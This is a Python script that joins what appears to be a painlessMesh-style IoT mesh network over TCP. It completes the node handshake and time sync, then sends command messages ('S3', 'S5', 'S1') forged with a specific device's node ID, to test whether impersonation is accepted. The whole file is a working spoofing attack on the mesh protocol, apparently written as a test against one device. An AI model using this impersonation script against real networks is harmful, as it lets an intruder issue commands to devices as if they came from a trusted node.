#!/usr/bin/env python3
"""Try sending S/M with the DEVICE's own nodeId (impersonation)."""
import socket, time, json, sys, random

HOST = '10.77.99.1'
PORT = 5555
# Use a different nodeId to handshake, then try impersonating the device
NODE_ID = random.randint(0x10000000, 0x7FFFFFFF) & 0xFFFFFFFF
while NODE_ID == 0x517B4D63:
    NODE_ID = random.randint(0x10000000, 0x7FFFFFFF) & 0xFFFFFFFF
print(f'Using nodeId=0x{NODE_ID:08X}')

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(20)
s.connect((HOST, PORT))
print('connected')

TIME_OFFSET = 0
def node_time():
    return int(time.monotonic() * 1_000_000) & 0xFFFFFFFF

def send_json(obj, label=''):
    payload = json.dumps(obj, separators=(',', ':')).encode() + b'\x00'
    s.sendall(payload)
    print(f'  [t={time.time():.1f}] SENT {label}')

def recv_all(end_time, label=''):
    app = []
    while time.time() < end_time:
        try:
            data = s.recv(8192)
            if not data:
                print(f'  [t={time.time():.1f}] connection closed ({label})')
                return app
            for f in data.split(b'\x00'):
                if not f.strip():
                    continue
                try:
                    j = json.loads(f)
                except Exception:
                    continue
                t = j.get('type')
                if t == 4:
                    msg = j.get('msg', {})
                    mt = msg.get('type')
                    if mt == 0:
                        send_json({'type': 4, 'dest': j['from'], 'from': NODE_ID, 'msg': {'type': 1, 't0': node_time() + TIME_OFFSET}}, 'TIME_REQ')
                    elif mt == 1:
                        send_json({'type': 4, 'dest': j['from'], 'from': NODE_ID, 'msg': {'type': 2, 't0': msg.get('t0', 0), 't1': node_time() + TIME_OFFSET, 't2': node_time() + TIME_OFFSET}}, 'TIME_REPLY')
                elif t == 5:
                    send_json({'nodeId': NODE_ID, 'type': 6, 'dest': j['from'], 'from': NODE_ID}, 'NS_REPLY')
                elif t in (8, 9):
                    app.append(j)
                    print(f'  [t={time.time():.1f}] *** APP MSG: {j!r}')
                else:
                    pass
        except socket.timeout:
            pass
    return app

# Phase 1: Handshake
print('\n=== Phase 1: handshake ===')
recv_all(time.time() + 12, 'phase 1')
send_json({'nodeId': NODE_ID, 'type': 5, 'dest': 0, 'from': NODE_ID}, 'OUR NS')
recv_all(time.time() + 5, 'after our NS')
send_json({'type': 4, 'dest': 0x517B4D63, 'from': NODE_ID, 'msg': {'type': 0}}, 'TIME_SYNC_REQ')
recv_all(time.time() + 10, 'time sync')

# Phase 2: Send S/M with from=DEVICE_ID (impersonation)
print('\n=== Phase 2: S3 with from=DEVICE (impersonation) ===')
send_json({'type': 8, 'dest': 0, 'from': 0x517B4D63, 'msg': 'S3\\r'}, 'S3 from device')
app1 = recv_all(time.time() + 8, 'after S3-imp')
print(f'  S3-imp returned {len(app1)} app msgs')

# Phase 3: Send S/M with from=DEVICE, type 9 single
print('\n=== Phase 3: S5 from device single ===')
send_json({'type': 9, 'dest': 0x517B4D63, 'from': 0x517B4D63, 'msg': 'S5\\r'}, 'S5 from device single')
app2 = recv_all(time.time() + 8, 'after S5-imp')
print(f'  S5-imp returned {len(app2)} app msgs')

# Phase 4: Try with our actual nodeId but in the device role
print('\n=== Phase 4: S1 from our nodeId, but to be echoed back as broadcast ===')
send_json({'type': 8, 'dest': 0, 'from': NODE_ID, 'msg': 'S1\\r'}, 'S1 from us')
app3 = recv_all(time.time() + 10, 'after S1')
print(f'  S1 returned {len(app3)} app msgs')

# Phase 5: Long listen
print('\n=== Phase 5: long listen 60s ===')
app_long = recv_all(time.time() + 60, 'long listen')
print(f'  long listen returned {len(app_long)} app msgs')
for a in app_long:
    print(f'    {a}')

s.close()
print('done')
